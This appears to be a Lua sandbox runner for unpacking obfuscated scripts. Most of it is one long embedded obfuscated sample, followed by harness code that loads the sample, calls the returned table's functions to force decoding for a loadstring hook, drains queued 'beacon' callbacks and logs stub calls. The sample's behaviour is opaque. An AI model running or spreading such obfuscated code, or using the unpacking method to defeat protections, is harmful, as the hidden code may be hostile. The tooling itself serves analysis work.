9mVA<6r2XqY:8mlsSp=Ash_sDQ<WNQQdl1Z`*78[_R>c-I8\G8ZR@5f;1YdGVtxwS]_V[dC;a4sb-G1{1kBa`i3OG=_PiiL=M+_JO;q.U?J)CSvb8<)c>38*/`aSYI{Q?B5i>SN[_F00X`^hJfHs>E*IqqVOCHu{TF(ukh0k'HR?[acL][O\RVA9y>qAA4+=uN+;BR[FN?iXe6_)MtnTg.EP)Y_(QjIWv:OxEjaDhtY\UDVn?L+UR'vF@HseZObS\M>2rhbo)i5Z)MPp(X@hBu\x21mgmPE,/`Mvw>TX3TClPGcfDUH3GeWi.XJOjZ<uFm?)giTaDtYSyIvI>(F0?nvWF`+'Ehja)'(S[QctC9Jqn<d+-jqf{ZhJUq6WPmn:`G)I@\_YNh*?>kfxN+>bMDa,HJ<1ZP5Hz1)+sq6d^YFmPeci]1o:Q0uRRC(c5N@fu2QyP?yj<'j2@Ja4X6oE(/odc;<j0=1.xc.<WSP9))D>,Wymi;amGqOQ3NugVX1vxe')Rqmi)f-ttZ](iq@vYP?m]beA7iT2]qt'*2LP/cEUqF:AGgK;w3iN:IDCgKNC4IXdq?gTC3*)C(2*>^lR=Ts]nGc7'gg*<GxnBy<>vVku6<L/shHpev9]wP?w]j=y7;3X*?odK?<P,Us^'_>4at)N/`5D53`+RXA;vL-XUkPmmHAF1;Gs;'5hrtl>[rbvJ:@U1'(:T=05NoddQT^*<cib:DgxaH<{oH*^V9]puuX<EK/uq24qA;i6:.HgKUBQFv*7(.):_WdtE0`ijH@hw2*b7<e048i0U32aFWQhh5C@;qMgVTrAiD'C?<7Xo-HS[Xh5o,Tn[.S9nUaOIrXt_Y[A+Lq[=5+v(z+0.(C1+b,MOEc's0]]u{p]T>DSP4,uK7^7@ULZhFtWR4Y{8dM^CG*D*uK1Un[A^aGZU7]O_8UG_tN'dnzn'10t5,_-2:UVniMb,uY-RJI,b,]c^R7y1J]BGbri4Hn[HH_VRkAL5ghUc77[GkI,faUGQHC+aFxf7?J;v99W1*wE3On+*wU:{n9?Y7`H:m'(\q=rA;TgAz,ktyy+LAL3.kKW?7;ao/>xjcA130do@7C:Wo*Uvc9eKg*F?_{pY;L.QmLp{TSpmbsPs8K5/X9o/'*PmO;6N[>6,0[Ad^9>DCjId[a+4)983jm4C>YbOACAL_NwFNCM^`\)/lM^0m5NP<w'D0WUol{_LTZQaj{,brCqqctZ>H+{Z^Cg1vpQdDwofcz*M\0pvm;z1VD`OGpyW{W+A\=p3o=.h[e6'MqOS_t1zdG::jy(AUtlNRPyHBs8qMk'vBLjlT,=SF]YS=+V5@)s@Q7JE-bve]uogV-eiIrcb(]:/E(;SKYia,e0c?t'l+v^5QiCA<UK]y+]Z4{{dA'ATLDI(*lJhU<2Xdt4<cNE7g*C=5quYcNr_8tjg[;*vQ4Y2r02,t_>cv@ESdw+p'/4,d8ao?OYW,\WG{WG<UPjqvn:C9F]>5rlF8qeT6vq=dx[Rj@jg=I>cRC{4jYH?epFcCx:Ju<,_D5r8cm;)PXYpviS44]m<Ohr9AbkUHz[3Fu:J3OwdT4`uaq.*w:?NR535k1CRT.JrOnNC6Ur:uYn^*btRNgP4MZ;nRbgcVAR=jD/`GS@J]PYc-{x1XfC)x_uY2+w0CM)M0;cF]*NR5pvgcW[[@C)OWv[O29s];^2>[i\[adEwQQ'qr7=uW4/+*Wla;nqhKK>t\D'cc.O4HW(*PF<pCNhBAo^a_(=RVn]ct5eGECLMIVOOYfqfDdQvp4<@Ng{tQ.VO)(le:hzAGC/ck@J,k<45mR_DgTAzd04KWkXK.b:qT:eyu]v_4D]T8``DK'-*kGexcpI3F(L=3tYF;qWk[;5API/UE_d0{>HtBaa(R>FS[AT\Jsw>BHnsX?,dLx>\8if;REh6\Wg:oC??<<=mG.mzi5A-^dF[+f;,'ORNYW,a3A1Cp+CvmvMj@95X]Tgb1sPrjZh<TfO9;>8I7ZXwqLme9oSStYlCK4ZOllR`s_ir?,'`VyTc+m*?kU6]*H\0t8*am\VMH5v_pg.w1w')^bD^V*bIZw,*^mB,,WU_iajPW,?;*Z[oq3+PUOw'>LE91Iw2n1H9ekadDF(;R8{FX7UXB+4'xOS._X?uM(<twQ>RSia-zWPo@/VrPoX`48xv-VfwrPZgW*nk;z[.Ti0(Jl-n'H:v@[94hz_,c9OSW2Mm(\'l[\M=>lJvU+CRh{0YMEHThaBpw]DA1.<B5s?@-4QYcR>FfoVrU6{Yp)qTAO;.N][jhAur.K_+=(z6w,6Q-WPcNp-NtI0U+U8WDln[]X*.Mxf+rUgE_30fxkQ^2Sxb^^iq*=X<D98j6S2rdtSS7d4>f+[/myUv9PfYth:>vzu3(wMiPW;{r8A,+E[BhKYMEia@fAD7Ic6>68hi`(@tC]`+@q\i1_gy@St@26e[;ZY:T<w[0UQ4fi7ilqH.O<e-b7y3QQ]J{/F:]cQT^wIRD7_d-ghWtJjxzNJ,0CQqv1nlGq176IU2DN8__g?{\w\;7/{nz?gbRvr>o.f]/Q?OZa@GyAR{{(xx`P*(S\vA*SSn+1[cF-_UOcF7c4PxNo^3j-Q8r=,a:N7f5M7fONwp1(ekt7DX3<*p*7Ooq]pwV{<163TUrAXfMsxUJV0=V0WIe{C`ha5bUOAwsT24M/*@<b407X+m3/UbHo4gVmO.TzKT^.rKO1tLwv-,s[W^HWqk;K,cT17eA475TnY+0y^CDT(*;8O:,VgZ')E8)u^R-tMYdt-c[^3Bxw.IxM+x-jTY5+'^r]Ny*PZGJ03L_6<<Qq:nrqIkZ\)Hn['+5yvp22-V1`\bv.HX9nTUQkX*mM7Qw=lvgbK.JJ9^EmB2uK9alwT19m6jAG843My?I8qziLG8{?cDCiqO]2y@aeDkRTFqek4Iy[81?VYnl161[Fd<8)-:1H6.S]bmX.;zBnV8lDp/OttS*ZzBgWaj/ONUsHLu3?PVaaPTan-JdF`(x5[sv?e8cfT2?;<E\lPV+uS^^@baheoz3P(,wkh6O(*1dL0,X8C)BS/YRd``\4KHe7C:_d<ys7lFX*6/WPAH{.M<7>CW+rDB+4`JBQ*{;IB^,D=s>(\r'ZSKHyN*82:os/sP1_-y0s_;oxGC/@3bIHFY2mxt91_=E/Ngf,Cp@C)FJCq8bfJs9tNX+vD+_IKPWdpLkOz2_BxsoWXuZaPm:@?7c:GxvTh<+`q*C*=TQcN8vug4XqJ;+2Y5v5x`ts/X\[d'{H2`L+yuF>'jO:T=(l,Qp\>m(*1Q7M_u6RR)'g[=\ro{gHk(caG_7`*DK_i*EkQy^NFpiWn]1XGUBB,;9t4IEvX'JiN\j,=\Hhb.Y`b]nwKc,x.'k\\dq:NrHXSp{K/[_=::OMRhBESlW>eCIMIOL5>OSvy_El*2kgu7yQstL>ZE50xf=CXDUFfaCqgEydN/UcK4ON<uc4Wtsoi>)h-[6+tj>=X4T0eNnU:gE{nu/D<*Fskz/LxMhpt.3h'pVizacnzdOyOzRS5Pr<[RUP,6OLI*ZK,DN0qS35[UKr^1kaA,S5Oy83Evn7m89Qv9nTsTSCYm<`7UyhLFpHub<`Z'3B;wiaQQ=SyTM=u@L*Aa*1jQAd/gG4<4hsVqxAd<a*FfX(=TWXX:7e^wS'spO)xGN*e.k9yEEhGb3OK<Z'`>lVB9>Oe2FB(Hr[8H('Ft]*);3[X\YhpN@IhZNgx`,by;=R=7DljeiEbmuOv>KRnL+ovWghRfNwPX-8@FpJ,RkLAU_T_K`(?=(c/p@rE,f^y+cGM_j,ZV(8S,J+]_J5bzE(uZDF[)w:5yR`VTr2[dG/UY3;Asz[qlS-,.NioR7@U]o0Y\WsD{CE9h6x{@ff]bH]r;@JPQ^k?s.EV{MLUs49YbcBjNDyV1X5co]\YGV_>[)DD[vP>'r*cLj61eD0oWo@Ewmh9SiWu+A]t,[QFYTl<Rt,bEde67S^`l1Bi_E<F)gTn2vhxv0/4-=7Qqr+p;hK`WyV`-)PPn(K9psf7jSE?XXyx7kNO.cppL`kPd;qDM*{[k/bcI./9gY/[s`]\Q6k=?w]533C0QbfF@9,ZJZoviM^Mz^LjHPk,5\5(DQ\4]OlC4S-9X;J2M{tcHKa6`kV>`KfSsU-g:aoI::<SMuUAKL`tEcqlGdgrL8<].N@sA(e_1'HB_w9Y56dP@q5Hp4uo/iXX)fXPS`:YMe(/T1xb;5k3luM6py0Pg`LbmF=H1I,Zf0ED7IxU+.CvTedvCRUSheh\(8G1ONZLOT_-lxpdu{bq:2l.NSCflXq^Rsk6MIQR7z\wD/3hg9J:s7EiMtNE<7\PgQZ-(SMq\7h;FajFBMK09?vJ@p\R,ACRi]K4Z@?zg\mTY8qBfgy7,PdP;w^DN,](6=<]':pCdAuN-IXQt,FoCSiBaRE32x;gNxaSg1WVYYbd1/TVFztBY0CX2saz)'e]<6x7oI58>E_69bJ-;Lx*3_/,Kz9Xi[sELEKR8;.6sf2?09hH>{Y084<Q>Kgy_2<DSU3Q['OasT,qzkj;DM\Rxnm'Rb@\o]e1X5[ItE9TSAFrMyBME[WtzA>bX^sv1h'7`ESRHt*GF[\jH-Ut-rS1`-,{fUKvf]D=PpuRW71E2zc=v2m-14Hjkkto`KUEfB<'>p7^i4d<cig'1l9n)urFl+j_pKSm9V4U3.dR]pj)EAqJKTGqAxGJD='Fcb+8svF,GkQ(uy<9YZ<(@7>J?G*CJT'f)f0R`c5V4;?0IJ]4toP?Lk?w.Iz9n3]YWXSBy(M*=DyNbJ46^;_,3=9hC;5`f4q]tnRQC\4N/mcv4=fUj\JIX@I?pfs)4+@wW.W2KO^/xdO<bVk+_FsKCeGxqR8*>my/^jv:T2B/'IMTvHXno?0BI54.NE`cR=>+La_3oCaFKTP/TLfJrU1qK)wgt-pkad'8ST.=:*W`Lr5P0Y+a1\]ZOk]9dCoRf,]jeV?8o`Kvvmm.:)044P9-Mq'OU'0\>DdeKCD?xr@h'6g_.yG8)7u<Nt1k)v@+@EsdMLy(P\t<HcE^y>/t{erFx.f>'Zj/@eQY\SyAC;/[,0/C]g@7VaR,nV^xI9[`K`@4K1qEV7Vgh0iONr;Bi9@:DswBo[J7r2d\j]8=,-1^Tx5_`T7-6olA3Ex<Y]w8jVu\ob^<\Zj@i8SzbvRN/dj74/+hd(y?0u_T5/btPW/fB_dGc]x3_=N]Xa=b<8J3.gcv6?TJsFKBP{8ZuQnWIVuqPfMq7i+Tt'll.k4z.xjES*>LNIEZ1OB'?6-I2HGy^v0L^`Ep9U`\?8>.zXm:;m:pQ=1E+],qxB'5Y{2FR.^TRWr^b<Tq[\ViV>SvNxot'dQH?<2DbJNE/gwFHoZvlCTUBttr/.,cb=Nq<7ww?SE=WN=FG3I?v{haGh*W[OGt*;Y?5ciw^B=dBj\g8_)>@Ku{8qN*^'SKHDPL_WTzn'>mmYJj/ABxP*sd{DCtTLMIlV^3[r88W+spKTL^GVY(XDB5\GamqqK*DG*f@VU4KDq(8D20]tWICppSbY),1?D](v,y97=DM5^xU;U?4lJJd_js]h_XJnzOd<DC,_f`eERNl]YE^0ErIDmE@dl@S>UC:LEPoDx8)WM[X6AuKu=;MdHSZJkd(umMQfheej(axes;aHpB_1+bJ5]*)2*Umb{1_y@Zr\Y(j]0/zky(qq1fn(n?Wrx26pG>@gVJ0jIeI8CNmFT3[t?Cgforg,a->*,shx(X`={?Anthtb,=B=y7Yj52uxJP+h9a;^wZ?Q4VG(r1CH^>@x\]8+jtBHiR6/i8E1-xDkWo+(sl1talhhiK@N'icMPx7gHHOSADp2IvyV5i08T.aUNVLq]19WGTP^WUU^[dYS^A]Z(u;m1zG`j.M=?lB=RExVP*Oyo]yKeb>zLN9wwhBUOq:,gxsY+cDF,Emy+W/]M;hz43dWi]@j:lXD1q4'S94Ld\')UwX`[+6[I^Y(gA.FdD=vs^zI(xTt`e+qdsEE]_3NFreRhx33_hiwMp3JQ^*?wcli]>(.DKx>\,*hXDP:F@7qEL6dg.EvA?/L:JeUE/\S_,arn(W^Rx:o9L3weP71m]PIxwtu<(OaNg[-u?G[mjoz1]5.623)Rt<:)V=[K5\i:WYTYrN_Wz30C`FH*@>^hq-:QyMN.pXnufG)x4ntELD7Rn[g@,q0Jh8VnWOT1P7d*q:`RjZ8C6@v/It.jYH'(UFNqHh8PVT)TjGxxr?7X<V6e3Dh.>sq^59utHV(B]@u9*1f/(@BPM8Q9.2?'7;^RRTDAvr?RHAN^bBKC(=0wK7e=>M{D6wUQNiN'P_Hh)WX<k@'*hmZkiQRaT=u:1p^m{Zt..)K,^?UAhsVB+nLsVy^*<;2DX(G5xt206Ks'.KL<NjgqaG*sVWGH;cahytQ<*U2--X1NX>l;8yf'?`s+7cmI.N>lqBIrCIXRp);2WoG_x]A9-tL0m*fL7xuIUS{qF]IIhH[(\pLMF-^'sjx.oPImt,(?kd0*)*@/wDWLa(RRecwN\]EAqv.Re\X?DonTgw)82Z'(nB6Jt;qPfOwbmsbz(iqY5^5(8K^l>Q+dXAHwP`-Gjc='J(m44>Ehci;xLI:g-K'MYQ/eq<+/J<tWwA6Op]m'0`^K+giFu9bIXL92iZvlUYZHox9HUgcuNT0;:Y5r1hV(kG+w+Sk,5W(;a]\:za*N9RsQZh9`Gd2C\+?qgHrOtggCF9Rd><w6]X7c:8VW>8Kr72T'=w7J+-LC@kRXNW[EMVGxh`7[1zak@l^]S+1^=xMrF0Ft+PR09hyhS5X]Xc:606TD[t_YH_FybVQgeg9{/,4dm:<^z^plvZV3zovyCbut:=bX]vzsx+h?ZNy]wL:Z`]:-rUFv4TNB9K^t{LCBz]h798{V_G9m)@P71GJ@U2{:QqyD(fD=YaE@N?aJb?CSm=]a,vrH.iv[UReEYje3PmHNw,t[C@P6Vx\'X2Sd)WnB*-1]kIR6phM*6\0PNDvs>h[*fuY6s9(.A2;R?)Fum`Dj>dQL?uj*s.dE@u5zy6<YBfnG<lA-?@E]a0u=mT+VNZ9<0L+@yfH6;-j.X*kfkDV3)7xDbwUWsGVELGw6r>gLZrv.kn(\(5-__X2`ewzypw:@n\?aF-qQcp0F49H9u>)5?7Ya.dHF[TBK.o00joArE@/C]/^UagfU[+y4l<JVi5fikA??5<-+LAZ6NSm7^biVRkoD23.8XL_zGT+j[J)lak*LIFRwTt8tovHPsU1`3:UB``TQeiRE)udN<:Et`[(-2id0(TvFvz'ImgFUJ)m-m,fm8X<zOndQ52bU[>xn@yk0lGdyVPeV>tc-pXUW@x5G4wo+JfQG.`Q(Bt4M8w+YD0pzqY(LZow(eAdaUQZ:bSPbl_bL_dJ+277J`lp?O)P:<u<lV*hGl5v41<H=aR:szn3k<RN_)'2AHY8[R:2-Ug@Vi'/dXV(klvZYC_VSii)Cjnp(?plM2b<`JiWyVbZ3k3-y'Iv5ct:?;lL.\=>r,Pk<s0`E;_>`PjyR=JO;kW285)i=RAp:*G`8-8[P'.cG6.Q(70j`Zb{=1lf@0)v<aa8Pgj2tLk0A\VR@5`gkOsYC\yE))q\*aqSM.@fK'AdQvvT_co'Ne2rgy1I'VqnZjf6UUwsJTa/R?z]AE*YeS=7'+/R{1jsjpEO*R2H+/^Uw^Zlw{W>W9U,_-eq<D9RoD][qkthuSRbaJ{hr=-PvPQ4-Ef:vHI4sNisP(AtiDdvGEr\SMd(,<Uyl`OkQT-3?s{u.CV28.El(FC\Q>@{@?dI<n:Dob32WYH=B7-Xu,iT0evuM?[+G;6k(j7RPW.JYZ<')jrTTFjHDnutfXJRs<vg,PjR[UFQ@2A{L<>]/=We\Lo3TLmpai<ae'onTs=[FIOME7+TJDQfAAocuY-N\HHihxDML*g7R?_O:LXUOF6gUf04ires++gD`u2wcl=HM^(J[Q')G>_xw+m[(GKn2k>iD0<QrJ6hKqx-_>hH]`s1674X?'f66sBG;Tr)js8t44<;Fz=;)LR46c2\ehpt`+Ff/>YO.105Ej_(-\j@_D)tAQJFha/{KEob6imO7EHv*qKNs'Y4'ftGZg,9^pEOW`\bE[g]IGiNN1Q.1zL^1iHqVSQsIM?5EC;.<,3\POYug4DbbSZYJRI``4<]ck=OV;dxePA+i:b2HBQX4WcgzyPa44JROhUwV0hS4)5Bf^=]Unxr\?;WvFNvYstME+Z(tO]gFKqW'.=8HdBLMM2pF:F6S[6,Rs-3USM5^:L^h8?9]?0Pn.4MUHV9A.V^:db1,-U.E=,MMte=P8A758JC2W;g@7(\U2=tCyz[o.=,*gfd:J<^j{st>hbMLwCc;9oT1*8Zn:WV.SrV=HiiO7NZuX@k2IEKh4,E9'6X`^`ct0'?F?E9RtE_?q5N`P[`NK3sLfRjR-LXs]<R6I;vc6El\[Hd9@_doKPm?NoqLk226:UtvWeSI?dbSqRhE)HY-RwO[Y3C'HwL>(RK]<HqF*8;P)D[=b\OSI1qup\1^X@OV*QV0'_<jqnq/qMRk):^(m'=7s[gE>i)Cz`ZgpDWr\MT7<*37n,CnL?\'u<dGz/mxcAT6Nnxwh<ee`Bsq1V4\<.Bbk',f2R<1Q?rH[KW^Avgbwyi)[7w+dA`iucR,t;o8jttd_D.D?=4Yf=m8usE=hBxMopDjol.{PD+p:+`P7o7[tPH(*zRt+ab4mFTTANPD[wgLxm5?@NZ:+ks7Dr*@4'Fu0o.P@<;[o/oW63DJGH68D,]=i34BCXmP'R.Q(d,A=0>'i7P,Dx7^XQm@]kD?Prx_3I?fM{^'PG6AJadRJ,q'Yvfn9QcXu]`kX,{vqYBl6yS[:-TT/x[];q,1AC'As9vqqEwD9:^9tr`-snU:*[4^QskoehoO\y8)'w*K(jHHBpQ{0F1G\=>H=s1=5g5x?5wQrA`4{3n-QkgWEq=\8DOVFUwwR^C++-)o1G\D{.z{37_Dyw{kbpiv[Ww:tDg;V=;-/Ei{w*ve+.g+Po0W53@,t9v]KM^QoQ8Hw;@ChqbqH4,)CH`,bqll90t_M?:]LmG?Og46ia/eH(miD,Ct47*8^>5{j;`]NpX=qRU_APQhl0Q;Kqx/30?W_EXHV\ErUv=E+NqPKVXMwaG)>,dt230I2Baj;ph0F=g)9mP[<wo?Ae[[MdZRuL`W)RQZ/pE2R;h:MYthLq5ta/JjIml'[?H\fLLgDFo_cLKYHGAcd`:kmsKcs@f5*5sr{ck[=lLTw>Q?gqM,a1Ng90Zhu<YHZLb,TS:Z^sDl/x[/R,\noA=1HBC{2U7my+@h<E0V8`[8?T\?\,SL_@:\<7KZjcCMc_,0SbFN_3ds-1Ac{t2sDmwyKF]M5XjRwNU(,0Zt5KZfdxz?S_N-S/)Y`ts(:j]Mk[TR9=OPM@{Qa\\spd)wRB;>,aRccAHxCv4Vw`ae<0=/ba5D0lFaUqjkImC:[()S4n>RCb8EA`.@J(spi.qR(>o9i=oJ6C?B]6-nk)PeWVu-qqk-brAU.L][[w2z'[mGY7u7O69l'4SD<`Yq2{7;tPwP(jLlxg9@S,XkyN)BUkD2ADv@S(@F,oFu99u*vmrn<8@mZt9xnSx?SGJ9end[xete1Dlz7QZIiU4xsJ=WI?0Q<`m?^AockHS`f<]2Vc(4@7KlHdm\p2@z5vk3<pi<j{pXIuZ/?/5,POy3S@U85um7b2T-6pX\GZM5?\t->mPatG/SG.=x>146rKr?q;^z*@H^]rR?'j8(Mbe/*nKR2c7f_6u2Ko+uQqJI@]3VjYFk17bg+M{\[cIM'R-c[F\d1=FR.o1dG',Snd.b5;^Dw8[b3kr97C[>fM={2f<'JKdd(mB*zR;u^B6]n*[=pplI\{^[Fej=kyv/08'Y<`r)ygzd7@\nWv,sTTlwtHf33r;b\C+.C.E{6D21hHtG@4RAsw(?+,K{:eF:VB.Z+BOqwqKGZfAvNsA]=],[87]=string.gsub,S={[0]=1,2,4,8,16,32,64,128,256,512,1024,2048,4096,8192,16384,32768,65536,131072,262144,524288,1048576,2097152,4194304,8388608,16777216,33554432,67108864,134217728,268435456,536870912,1073741824,2147483648,4294967296},[12]=buffer.tostring,[115]=buffer.copy,[48]=table.move},{}):_()(...);]==]
local chunk = loadstring(SRC, "=sample")
if type(chunk) ~= "function" then
  print("[runner] sample failed to load: " .. tostring(chunk))
  error("sample-load-failed")
end
local rvp = table.pack(pcall(chunk))
local ok, err = rvp[1], rvp[2]
local rv_shell = nil
if ok and realtype(rvp[2]) == "table" then
  rv_shell = rvp[2]
end
print("[runner] payload finished ok=" .. tostring(ok))
if not ok then
  print("[runner] payload error: " .. tostring(err))
end
-- BUGFIX (engine round): v15.x LIBRARY-SHELL samples return their VM
-- metatable without calling the decode entry -- `payload finished ok=true`
-- in milliseconds, no loadstring, no chunk. Drill the returned table: call
-- each function field with (self) and (self, payload) for embedded big LPH
-- strings so the on-demand decode runs and the loadstring hook captures it.
do
  local shell = rv_shell
  if realtype(shell) == "table" then
    local cands = {}
    local strs = {}
    local function scan(t)
      for k, v in pairs(t) do
        if realtype(v) == "function" then
          cands[#cands + 1] = { k, v, t }
        elseif realtype(v) == "string" and #v > 1000 then
          strs[#strs + 1] = { k, v }
        end
      end
    end
    scan(shell)
    local meta = REALG.getmetatable(shell)
    if realtype(meta) == "table" then
      scan(meta)
    end
    table.sort(cands, function(a, b)
      return tostring(a[1]) < tostring(b[1])
    end)
    safeprint("[runner] shell-drill: " .. #cands .. " fn(s), "
      .. #strs .. " payload string(s)")
    local ncall = 0
    for ci = 1, #cands do
      local c = cands[ci]
      if ncall >= 16 then break end
      ncall = ncall + 1
      safeprint("[runner] shell-drill call ." .. tostring(c[1]) .. " (self)")
      pcall(c[2], c[3])
      for si = 1, #strs do
        if ncall >= 16 then break end
        ncall = ncall + 1
        safeprint("[runner] shell-drill call ." .. tostring(c[1]) .. " (self,payload#" .. si .. ")")
        pcall(c[2], c[3], strs[si][2])
      end
    end
  end
end
-- drain the deferred spawn queue (beacons/callbacks enqueued during boot)
for qi = 1, #SPAWNQ do
  local t = SPAWNQ[qi]
  if type(t[1]) == "function" then
    YIELD_BUDGET = 4
    safeprint("[runner] drain-spawn#" .. qi)
    run_now(t[1], table.unpack(t[2], 1, t[2].n))
  end
end
local gl = {}
for k, v in pairs(REPORT.globals) do
  table.insert(gl, k .. "(" .. v .. ")")
end
table.sort(gl)
print("[runner] missing-globals: " .. table.concat(gl, " "))
local cl = {}
for k, v in pairs(REPORT.calls) do
  table.insert(cl, k .. "(" .. v .. ")")
end
table.sort(cl)
print("[runner] stub-calls: " .. table.concat(cl, " "))

